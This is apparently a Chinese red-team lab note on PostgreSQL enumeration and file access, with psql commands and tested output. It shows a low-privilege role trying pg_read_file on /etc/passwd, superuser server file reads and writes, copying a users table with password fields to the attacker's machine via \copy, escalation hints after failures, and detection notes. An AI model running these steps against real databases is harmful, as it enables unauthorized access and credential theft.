# PostgreSQL 枚举与文件（R-DB-06）

- 适用系统与版本：Linux；实测 PostgreSQL 18.6（Kali GNU/Linux Rolling 2026.3，WSL2）。
- 前提：靶场 `app`（只 `SELECT` `public.users` + `CONNECT`）与 `postgres`（superuser）。
- 占位符：`<HOST>`、`<PORT>`、`<USER>`、`<PASSWORD>`、`<DB>`。
- 证据状态：靶场实测（`work/redteam/lab-20261227/raw/run1.txt` 第 151–194 行；`raw/run2.txt` 第 193–246 行）。

## 表结构枚举

```bash
# \dt 列当前库表；\d <表> 看列/索引/约束；\d+ 更详细
psql -h <HOST> -p <PORT> -U app -d appdb -c '\dt'
psql -h <HOST> -p <PORT> -U app -d appdb -c '\d users'
# information_schema 查询（不依赖 psql 元命令）
psql -h <HOST> -p <PORT> -U app -d appdb -c \
 "SELECT table_schema,table_name FROM information_schema.tables WHERE table_schema='public';"
psql -h <HOST> -p <PORT> -U app -d appdb -c \
 "SELECT column_name,data_type FROM information_schema.columns WHERE table_name='users';"
```

实测（`run1.txt:151-186`）：`\dt` 只列 `public.users`；`\d users` 显示 `id integer NOT NULL default nextval('users_id_seq')`、`users_pkey` 主键；information_schema 返回同 4 列（`id integer / name text / passwd text / role text`）。

## 当前权限

```bash
# 直接问服务器「我能不能读这张表/调这个函数」
psql -h <HOST> -p <PORT> -U app -d appdb -c \
 "SELECT current_user, has_table_privilege('users','select'), has_function_privilege('pg_read_file(text)','execute');"
```

实测（`run1.txt:164-165`）：`app | t | f`。判读：`has_table_privilege('users','select')=t` 才能读；`has_function_privilege('pg_read_file(text)','execute')=f` 说明 `pg_read_file` **不可调用**（pg_read_file 默认授予 `pg_read_server_files` 角色，superuser 才有）。

## 写操作与系统函数被拒

```bash
psql -h <HOST> -p <PORT> -U app -d appdb -c 'CREATE TABLE t1(x int);'
psql -h <HOST> -p <PORT> -U app -d appdb -c "SELECT pg_read_file('/etc/passwd');"
psql -h <HOST> -p <PORT> -U app -d appdb -c "COPY (SELECT 1) TO '/tmp/out.txt';"
```

实测（`run1.txt:187-194`、`run2.txt:233-246`）：

```text
ERROR:  permission denied for schema public
ERROR:  permission denied for function pg_read_file
ERROR:  permission denied to COPY to a file
DETAIL:  Only roles with privileges of the "pg_write_server_files" role may COPY to a file.
HINT:  Anyone can COPY to stdout or from stdin. psql's \copy command also works for anyone.
```

判读：18.x 的新库默认把 `public` 的 CREATE 权限收回（`pg_database_owner` 所有），普通角色不能建表；`COPY TO/FROM` 文件需要 `pg_write_server_files`/`pg_read_server_files`。**注意**：`psql` 的 `\copy`（客户端侧）对任何能执行 SELECT 的账号都可用，用来把查询结果落到**攻击机本地**文件——`\copy (SELECT * FROM users) TO 'users.csv' CSV HEADER`。

```bash
# 实测中 superuser 可读文件、可 COPY 到服务器文件系统
psql -h <HOST> -p <PORT> -U postgres -d postgres -c "SELECT pg_read_file('/etc/hostname');"
psql -h <HOST> -p <PORT> -U postgres -d postgres -c "COPY (SELECT 1) TO '/tmp/out.txt';"
```

实测（`run2.txt:233-246`）：`pg_read_file` 返回主机名 `WangWeiCM-Workspace\n`；`COPY TO` 成功 `COPY 1` 并生成 2 字节文件。

## 失败输出与下一分支

- `permission denied for schema public` → 该角色无 CREATE；找 `pg_database_owner` 成员或有 `CREATE` 授权的角色。
- `permission denied for function pg_read_file` → 无 `pg_read_server_files`/superuser；试 `pg_ls_dir`、`pg_stat_file` 看有无同样拒绝。
- `permission denied to COPY to a file` → 用 `\copy`（客户端侧）替代。
- `relation "users" does not exist` → 未设 `search_path` 或库连错；用 `public.users` 全名。
- `ERROR: function has_table_privilege(text, unknown) does not exist` → 参数类型没匹配；照上面写 `has_table_privilege('users','select')`。

## 对应检测观测

- superuser 调用 `pg_read_file`、`COPY TO` 写服务器文件会在 PG 日志（`log_statement='all'` 时）留下完整 SQL；默认只记错误级别。
- 普通账号大量查询 `information_schema` 与 `has_*_privilege` 属于权限探测，可结合 `pg_stat_activity` 和审计扩展（如 `pgaudit`）发现。

## 来源与许可

- 命令来自 PostgreSQL 18.6 实测与官方文档；PostgreSQL 为 PostgreSQL License。
- 原始输出在 `work/redteam/lab-20261227/raw/run1.txt`、`raw/run2.txt`（本地）。
